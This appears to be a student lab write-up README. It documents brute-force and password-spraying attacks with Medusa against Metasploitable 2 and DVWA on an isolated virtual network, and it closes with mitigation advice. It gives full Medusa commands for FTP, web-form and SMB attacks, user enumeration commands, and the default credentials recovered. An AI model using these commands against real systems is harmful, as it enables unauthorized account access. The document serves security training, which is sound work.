# 🛡️ Medusa Challenge - Brute Force Attack Simulation

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white)
![Metasploitable](https://img.shields.io/badge/Metasploitable-2-red?style=for-the-badge)
![Security](https://img.shields.io/badge/Security-Offensive-critical?style=for-the-badge)

> **⚠️ DISCLAIMER**: This project is exclusively for educational purposes. All tests were performed in a controlled and isolated environment.
---

## Index

- [About the Project](#about-the-project)
- [Learning Objectives](#learning-objectives)
- [Test Environment](#test-environment)
- [Methodology](#methodology)
- [Scenario 1: Brute Force on FTP](#scenario-1-brute-force-on-ftp)
- [Scenario 2: Attack on Web Form (DVWA)](#scenario-2-attack-on-web-form-dvwa)
- [Scenario 3: Password Spraying on SMB](#scenario-3-password-spraying-on-smb)
- [Mitigation Measures](#mitigation-measures)
- [Lessons Learned](#lessons-learned)
- [References](#references)

---

## About the Project

This project documents the practical implementation of penetration tests using **Kali Linux** and the **Medusa** tool to simulate brute force attacks on different services. The goal is to understand common authentication vulnerabilities and develop skills in offensive security testing.

### Technologies Used

- **Kali Linux 2024.x**: Operating system for penetration testing
- **Medusa 2.2**: Modular brute force tool
- **Metasploitable 2**: Intentionally vulnerable VM for testing
- **DVWA (Damn Vulnerable Web Application)**: Vulnerable web application
- **VirtualBox**: Virtualization platform

---

## Learning Objectives

Upon completing this challenge, I was able to:

✅ Understand the fundamentals of brute force attacks
✅ Configure isolated environments for security testing
✅ Use Medusa for auditing different protocols
✅ Identify and exploit authentication vulnerabilities
✅ Document technical processes clearly and structured
✅ Propose mitigation measures and best security practices

---

## Test Environment

### Network Diagram

![Network Diagram](images/diagrama-rede.png)

### Virtual Machine Specifications

#### 🔵 Kali Linux (Attacker)
- **Operating System**: Kali Linux 2024.3
- **IP**: `192.168.56.101`
- **Resources**: 2 CPU cores, 4GB RAM
- **Tools**: Medusa, Nmap, Enum4linux, Wireshark

#### 🔴 Metasploitable 2 (Target)
- **Operating System**: Ubuntu 8.04 (Hardy)
- **IP**: `192.168.56.102`
- **Resources**: 1 CPU core, 512MB RAM
- **Vulnerable Services**: FTP (21), SSH (22), SMB (139/445), HTTP (80)

### Network Configuration

```
Network Type: Host-Only Adapter
Subnet: 192.168.56.0/24
Gateway: 192.168.56.1
DHCP: Disabled (static IPs configured)
```

**Connectivity Verification:**
```bash
# From Kali to Metasploitable
ping -c 4 192.168.56.102

# Port scan
nmap -sV 192.168.56.102
```

---

## 🎯 Scenario 1: Brute Force on FTP

### Objective
Discover valid credentials for the FTP service using brute force attack.

### Reconnaissance

```bash
# Check if FTP is active
nmap -p 21 -sV 192.168.56.102
```

**Result:**
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

### Attack Execution

#### Command Used
```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp \
       -v 6
```

**Parameters:**
- `-h`: Target host
- `-U`: User list
- `-P`: Password list
- `-M`: Module (ftp)
- `-v 6`: Verbose mode (maximum detail)


### Validation

```bash
# Connect via FTP with discovered credentials
ftp 192.168.56.102
# User: msfadmin
# Password: msfadmin

# Commands executed after login
ftp> ls
ftp> pwd
ftp> quit
```

✅ **Status**: Access confirmed successfully!

### Vulnerability Analysis

**Why did the attack work?**
1. ❌ Default credentials kept (msfadmin:msfadmin)
2. ❌ No login attempt limitation
3. ❌ Absence of automatic blocking mechanisms
4. ❌ FTP protocol without encryption

**Impact:**
- Full access to file system
- Possibility of uploading malicious files
- Exposure of sensitive data

---

## 🌐 Scenario 2: Attack on Web Form (DVWA)

### Objective
Break web application authentication using automated brute force.

### Reconnaissance

**Target URL:** `http://192.168.56.102/dvwa/login.php`

```bash
# Access DVWA
firefox http://192.168.56.102/dvwa &
```

**Form Analysis:**
- Method: POST
- Fields: `username`, `password`, `Login`
- Error message: "Login failed"
- Security level: Low

### Attack Execution

#### Command Used
```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -v 6
```

**Specific Parameters:**
- `FORM`: Form path
- `FORM-DATA`: POST fields structure
- `DENY-SIGNAL`: Failure indicative message


**Discovered Credentials:**
```
User: ? [admin]
Password: ? [password] -> output with alternating combinations, I couldn't complete this task, I went trial and error.
```

### Validation

1. Access `http://192.168.56.102/dvwa/login.php`
2. Enter credentials: `admin` / `password`
3. ✅ Login successful - Dashboard accessible

### Vulnerability Analysis

**Why did the attack work?**
1. ❌ Absence of CAPTCHA
2. ❌ No rate limiting
3. ❌ Extremely weak password
4. ❌ Revealing error messages
5. ❌ No blocking for failed attempts

**Impact:**
- Access to administrative area
- Possibility to execute commands on the server
- Exploitation of other vulnerabilities (SQL Injection, XSS, etc.)

---

## 🔐 Scenario 3: Password Spraying on SMB

### Objective
Use password spraying technique to discover SMB credentials through user enumeration.

### Reconnaissance

#### User Enumeration

```bash
# Method 1: enum4linux
enum4linux -U 192.168.56.102

# Method 2: Nmap script
nmap -p 139,445 --script smb-enum-users 192.168.56.102
```

**Enumerated Users:**
```
- root
- sys
- msfadmin
- postgres
- user
- service
```

#### Share Verification

```bash
smbclient -L //192.168.56.102 -N
```

**Identified Shares:**
```
tmp
opt
IPC$
ADMIN$
```

### Attack Execution

#### Strategy: Password Spraying
Test a common password on multiple users (avoids individual account blocking).

```bash
# Password spraying with password "password"
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -p password \
       -M smbnt \
       -v 6

# If no success, complete brute force
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M smbnt \
       -t 2
```

**Parameters:**
- `-p`: Single password (password spraying)
- `-t 2`: 2 parallel threads

**Discovered Credentials:**
```
User: msfadmin
Password: msfadmin
```

### Validation

```bash
# Access share with valid credentials
smbclient //192.168.56.102/tmp -U msfadmin

# Execute commands
smb: \> ls
smb: \> pwd
smb: \> quit
```

✅ **Status**: Share access confirmed!

### Vulnerability Analysis

**Why did the attack work?**
1. ❌ User enumeration enabled
2. ❌ SMBv1 active (vulnerable protocol)
3. ❌ Weak and predictable credentials
4. ❌ No account blocking policy
5. ❌ Guest access enabled

**Impact:**
- Access to shared files
- Possibility of lateral movement on the network
- Exposure of sensitive corporate data

---

## 🛡️ Mitigation Measures

For complete details on security recommendations, see: **[docs/mitigation.md](docs/mitigation.md)**

### Summary of Main Measures

#### 🔴 Critical Priority
1. **Strong Password Policies**
   - Minimum 12 characters
   - Mandatory complexity
   - No password reuse

2. **Multi-Factor Authentication (MFA)**
   - Mandatory for administrative accounts
   - Recommended for all users

3. **Rate Limiting**
   - Maximum 3-5 attempts per minute
   - Temporary blocking after consecutive failures

4. **Disable Insecure Protocols**
   - Migrate FTP → SFTP/FTPS
   - Disable SMBv1 → use SMBv3

#### 🟡 High Priority
5. **CAPTCHA on Web Forms**
6. **Web Application Firewall (WAF)**
7. **Network Segmentation**
8. **Monitoring and Alerts**

#### 🟢 Best Practices
9. **Regular Log Auditing**
10. **Patch Management**
11. **User Training**
12. **Periodic Penetration Tests**

---

## 📚 Lessons Learned

### Developed Technical Skills

1. **Virtualized Environment Configuration**
   - Creation of isolated networks
   - VM management with VirtualBox
   - Connectivity troubleshooting

2. **Offensive Security Tools**
   - Mastery of Medusa and its modules
   - Use of Nmap for reconnaissance
   - Enumeration with enum4linux

3. **Vulnerability Analysis**
   - Identification of attack vectors
   - Ethical exploitation of authentication flaws
   - Correlation between vulnerability and impact

4. **Technical Documentation**
   - Structuring pentest reports
   - Systematic evidence recording
   - Clear communication of technical findings

### Important Insights

💡 **Brute force attacks are surprisingly effective against weak credentials**, even with basic tools.

💡 **Defense in depth is essential**: a single measure (ex: strong password) is not enough; multiple controls must be combined.

💡 **User enumeration is a critical vector**: facilitates password spraying and targeted attacks.

💡 **Monitoring is as important as prevention**: detecting ongoing attacks allows quick response.

### Challenges Faced

1. **Initial network configuration**:
   - Problem: VMs didn't communicate
   - Solution: Check Host-Only Adapter configuration and static IPs

2. **Medusa syntax for web-form**:
   - Problem: Difficulty structuring FORM-DATA
   - Solution: Request analysis with Burp Suite to identify correct fields

3. **Performance with large lists**:
   - Problem: Extensive wordlists took too long
   - Solution: Optimize lists focusing on most probable credentials

---

## 🔗 References

### Official Documentation
- [Medusa Documentation](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Kali Linux Tools](https://www.kali.org/tools/)
- [Metasploitable 2 Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA Documentation](https://github.com/digininja/DVWA)

### Articles and Tutorials
- [OWASP - Broken Authentication](https://owasp.org/www-project-top-ten/)
- [NIST - Digital Identity Guidelines](https://pages.nist.gov/800-63-3/)
- [Password Spraying Attacks Explained](https://www.crowdstrike.com/cybersecurity-101/password-spraying/)

### Tools Used
- [VirtualBox](https://www.virtualbox.org/)
- [Enum4linux](https://github.com/CiscoCXSecurity/enum4linux)
- [Nmap](https://nmap.org/)
- [Wireshark](https://www.wireshark.org/)